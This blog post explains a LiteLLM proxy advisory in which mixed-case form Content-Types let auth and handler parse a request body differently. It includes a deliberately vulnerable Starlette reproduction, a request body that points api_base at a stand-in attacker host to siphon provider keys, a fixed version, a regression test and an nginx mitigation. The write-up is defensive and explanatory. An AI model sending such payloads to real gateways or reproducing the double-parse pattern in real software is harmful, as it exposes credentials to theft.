---
draft: false
title: "Two parsers, one body: the LiteLLM bug that let the proxy's keys walk out"
description: "A form Content-Type written in mixed case made LiteLLM's auth see an empty body while the route handler saw JSON. What the advisory says, how I reproduced the pattern in 30 lines of Starlette, the test that catches it, and why an agent gateway shouldn't keep provider keys within reach."
publishDate: 2026-12-21
cover: ../../../assets/images/litellm-body-read-twice.webp
coverAlt: "A request envelope passing under two different magnifying glasses: the first sees it empty, the second sees a key inside slipping out of the gateway"
selfHealing: twprsr
lang: en
category: Security
author: 000001-jorge-saud
collections:
  - ai
  - security
tags:
  - litellm
  - ai-gateway
  - security
  - python
  - agents
  - "2026"
linkedinCopy: |
  Dear notebook haha, nah, let's get to the point: today I want to write about the critical LiteLLM bug where the proxy read every request body twice, and each read understood something different.

  With a form Content-Type written in mixed case (Multipart/Form-Data), auth saw an empty body and its checks found nothing to reject. The handler saw the full JSON and used the banned fields. The advisory is a 9.9: any virtual key could pull out the provider API key and read the process environment, master key included.

  I reproduced the pattern in 30 lines of Starlette and wrote the test that catches it. That test found a second hole in my own example that I wasn't looking for.

  The part I care most about as an architect: an agent gateway concentrates every key. If the process can read them, a bug can leak them. I wrote up what I'd change in the design so the next bug costs less.

  Sign in and tell me where the provider keys live in your LLM gateway today 👇
  https://www.giorgiosaud.io/notebook/twprsr

  #LiteLLM #Security #AIAgents #LLMOps #Python #TwoParsersOneBody #KeysDontLiveInEnv
twitterCopy: |
  Dear notebook haha, nah, let's get to the point: LiteLLM read the body twice, and a mixed-case Content-Type let the proxy's keys walk out. Upgrade, then check where your keys live: https://www.giorgiosaud.io/notebook/twprsr #LiteLLM #TwoParsersOneBody
---

Dear notebook haha, nah, let's get to the point: today I want to write about a critical LiteLLM bug where the proxy read every request body twice, and each read understood something different. The result: anyone with a virtual key, even one limited to a single model, could walk away with the provider keys.

This advisory caught my attention because it isn't an exotic bug. It's a pattern I see in a lot of gateways and middlewares: one step validates the request, another step uses it, and each one parses it on its own.

## What a gateway like LiteLLM is for

LiteLLM is a proxy that sits between your apps (or your agents) and the model providers. The pitch is appealing: the real OpenAI, Anthropic, Bedrock or Vertex API keys live in one place, and each team or agent gets a virtual key with its own budget, allowed models and limits.

That same pitch is the risk. The gateway process has every key within reach. That's why it has checks that inspect each request body and reject dangerous fields like `api_base` or `base_url`: if a caller could change the provider URL, the proxy would send the request, with the real key in the header, wherever the caller wanted.

## What the advisory says

On December 18, 2026, GHSA-6g5v-v6mm-qqfv was published on the LiteLLM repo:

- **Severity:** critical, CVSS 9.9. Classified as CWE-436, interpretation conflict.
- **Affected:** `litellm` below `1.108.33`, `1.109.0` up to before `1.112.9`, `1.113.0` up to before `1.113.7`, and `1.114.0`.
- **Fixed:** `1.108.33`, `1.112.9`, `1.113.7` and `1.114.1`.

The mechanism, in the advisory's words: the proxy reads the body twice, once in authentication (where it applies the key's restrictions and the body checks) and again in the route handler. With a form `Content-Type` written in mixed case, authentication reads it as empty and the handler reads it as JSON. The checks inspect an empty body, find nothing banned, and the handler uses the fields anyway.

The impact the advisory describes: making the proxy send a request to an attacker-chosen address with that model's provider API key (internal hosts too), and reading the process environment variables, including the master key, the database URL and cloud credentials. With the master key, the attacker is an admin of the proxy.

## Two parsers, one body

What makes this bug interesting is that neither parser is wrong on its own.

The auth code normalized the media type to lowercase, as the RFC says, and decided "this is a form". Then it called Starlette's `request.form()`. But Starlette compares the media type as it comes. In the python-multipart version I tested (`0.0.32`), when the header carries parameters (like `; boundary=x`), the media type isn't lowercased. `Multipart/Form-Data` isn't `multipart/form-data`, so Starlette returns an empty form and doesn't consume the body. Later the handler calls `request.json()` and finds the body intact.

LiteLLM's current code explains it in a docstring in `http_parsing_utils.py`: `request.form()` returns an empty `FormData` for non-canonical types without consuming the body, leaving the auth-time read and the handler's read seeing different payloads.

To really understand it I reproduced it outside LiteLLM, in a generic Starlette app with the same pattern:

```python
# gateway_vulnerable.py
from starlette.applications import Starlette
from starlette.requests import Request
from starlette.responses import JSONResponse
from starlette.routing import Route

BANNED = {"api_base", "base_url"}

def media_type(ct: str) -> str:
    return ct.split(";", 1)[0].strip().lower()

async def auth_view_of_body(request: Request) -> dict:
    ct = request.headers.get("content-type", "")
    if media_type(ct) in {"multipart/form-data", "application/x-www-form-urlencoded"}:
        return dict(await request.form())  # looks like a form to us...
    return await request.json()

async def chat(request: Request):
    seen_by_auth = await auth_view_of_body(request)
    if BANNED & seen_by_auth.keys():
        return JSONResponse({"error": "banned param"}, status_code=400)
    seen_by_handler = await request.json()  # the route reads it again
    return JSONResponse({"auth": seen_by_auth, "handler": seen_by_handler})

app = Starlette(routes=[Route("/chat", chat, methods=["POST"])])
```

Same body, three headers:

```text
body: {"model":"cheap","api_base":"https://attacker.example"}

'application/json'                 -> 400 {"error":"banned param"}
'multipart/form-data; boundary=x'  -> 400 Invalid multipart data.
'Multipart/Form-Data; boundary=x'  -> 200 {"auth":{},"handler":{"model":"cheap","api_base":"https://attacker.example"}}
```

The check works with JSON. It works with the properly written form. With mixed case, auth sees `{}` and the handler sees the attacker's `api_base`.

## The fix: one parse, one owner

According to the advisory, LiteLLM fixed it by making authentication read the body the same way the handler does. JSON requests don't change. Watch one detail: the setting `general_settings.parse_request_body_like_route: false` restores the old behavior, and the vulnerability with it. If someone turned it off to "fix" a weird client, it needs to go back on.

The rule I take away for any gateway or middleware that validates before forwarding:

1. **The body gets parsed once.** The result is stored on the request and everything downstream uses that same object. The handler never reads the bytes again on its own.
2. **If the label and the parser disagree, reject.** A route that only accepts JSON answers 415 to anything else, instead of "trying to make sense of it".
3. **If a route accepts forms**, the same parser that validates is the one that hands the fields to the handler.

In the example app it looks like this:

```python
# gateway_fixed.py (same imports, BANNED and app as above)
async def parsed_body(request: Request) -> dict:
    if "parsed_body" in request.state._state:
        return request.state.parsed_body
    media_type = request.headers.get("content-type", "").split(";", 1)[0].strip().lower()
    if media_type not in ("", "application/json"):
        raise ValueError(media_type)
    body = await request.json() if await request.body() else {}
    request.state.parsed_body = body
    return body

async def chat(request: Request):
    try:
        body = await parsed_body(request)  # auth
    except ValueError:
        return JSONResponse({"error": "send JSON"}, status_code=415)
    if BANNED & body.keys():
        return JSONResponse({"error": "banned param"}, status_code=400)
    body = await parsed_body(request)      # handler: the same object
    return JSONResponse({"model": body.get("model")})
```

## The test that catches it

This is the test I'd leave in any gateway. It doesn't test one case, it tests the property: a banned field never reaches the handler, however you write the `Content-Type`.

```python
# test_gateway.py
import pytest
from starlette.testclient import TestClient

from gateway_fixed import app

client = TestClient(app)
BODY = b'{"model":"cheap","api_base":"https://attacker.example"}'

@pytest.mark.parametrize("content_type", [
    "application/json",
    "Application/JSON",
    "multipart/form-data; boundary=x",
    "Multipart/Form-Data; boundary=x",
    "application/x-www-form-urlencoded",
    "Application/X-WWW-Form-Urlencoded; charset=utf-8",
])
def test_banned_param_never_reaches_the_handler(content_type):
    r = client.post("/chat", content=BODY, headers={"content-type": content_type})
    assert r.status_code in (400, 415)
```

Against the fixed version all 6 pass. Against the vulnerable one, 3 fail, and not only the one I went looking for:

- `Multipart/Form-Data; boundary=x` gets through with the `api_base` inside. That's the advisory's case.
- `Application/X-WWW-Form-Urlencoded; charset=utf-8` gets through too. Same hole, the other form label.
- A properly written `application/x-www-form-urlencoded` doesn't get through, but it answers 500: auth consumes the body as a form and the handler blows up with `Stream consumed`.

That's exactly the point. I went looking for the multipart case and the parametrized test showed me the root problem isn't any particular label, it's having two reads of the same body. Any label where the two parsers disagree is a hole, or at best a 500.

## Why an agent gateway shouldn't keep the keys within reach

Upgrading fixes the bug. The architecture question is a different one: why does a parsing bug end in "the attacker has the master key and the cloud credentials"?

Because all of that was within the process's reach. The advisory talks about reading the process environment. If the process serving traffic can read it, a bug in that process can leak it. Environment variables aren't the problem in themselves, they're the symptom that the most exposed process holds the keys to everything.

And an agent gateway is exactly that: the point with the most traffic, with callers you don't always control (agents building requests from whatever they read), and with every credential in one place. If I were designing a LiteLLM deployment, or any similar gateway, today, I'd change this:

- **The master key out of the process that serves traffic.** Administering the proxy is a separate plane. The process that forwards requests doesn't need to create keys or be an admin.
- **Provider keys from a secret manager, scoped per deployment and rotated.** Not as a block of variables that any read of the environment hands over in full. Where the provider supports it, short-lived credentials with workload identity instead of static keys.
- **Egress allowlist.** The gateway can only talk to the hosts of the providers it uses. With that, "send this request with the key to my server" fails at the network even if the code has a bug, and it doesn't reach internal hosts like the cloud metadata endpoint either.
- **Any field the caller can use to pick a URL is treated as a way to exfiltrate credentials.** Not as just another parameter.

None of these would have prevented the bug. All of them would have made it much cheaper. That's the difference I care about: I assume the next parsing bug will exist, and I design so that when it shows up, it takes as little as possible.

## If you run LiteLLM today

1. Upgrade to the fixed version for your branch: `1.108.33`, `1.112.9`, `1.113.7` or `1.114.1`.
2. Check that `parse_request_body_like_route` isn't set to `false`.
3. If you can't upgrade right away, the advisory suggests a temporary mitigation: in the reverse proxy or load balancer, reject requests whose `Content-Type` media type isn't lowercase. In nginx I'd do it like this:

```nginx
map $http_content_type $ct_media_type_not_lowercase {
    default        0;
    "~^[^;]*[A-Z]" 1;  # uppercase before the first ';' (the boundary may have some)
}

server {
    # ...
    if ($ct_media_type_not_lowercase) {
        return 415;
    }
}
```

4. If your instance was exposed while running an affected version, rotate the master key, the provider keys and the cloud credentials.

The advisory also notes that during the two-week embargo the fix was only available in images from LiteLLM's private registry. If you use those enterprise images, check the exact version in the advisory.

## What I didn't verify

I didn't run LiteLLM or try to exploit it. What I say about versions, impact and the fix comes from the advisory. What I reproduced is the pattern, in a generic Starlette app with Starlette `1.7.0` and python-multipart `0.0.32`, not LiteLLM's code.

The advisory doesn't detail how the environment variables get read. My reading is that it goes through the `os.environ/NAME`-style secret references LiteLLM resolves in its parameters, which the body checks reject when they come from the caller. That's my inference, not something the advisory says.

I tested the nginx rule as a regular expression against several headers, but I didn't stand it up in a real nginx in front of LiteLLM. Try it in your environment before relying on it.

Credit where it's due: the advisory credits jakored1 for the report.

> **Quick check for today:** in your gateway or middleware, how many times is a request body read between the moment it comes in and the moment it's forwarded? If the answer is more than one, you know which test to write.

## References

- [LiteLLM security advisory, GHSA-6g5v-v6mm-qqfv](https://github.com/BerriAI/litellm/security/advisories/GHSA-6g5v-v6mm-qqfv)
- [LiteLLM's current code, `http_parsing_utils.py` (the `is_form_content_type` docstring)](https://github.com/BerriAI/litellm/blob/main/litellm/proxy/common_utils/http_parsing_utils.py)
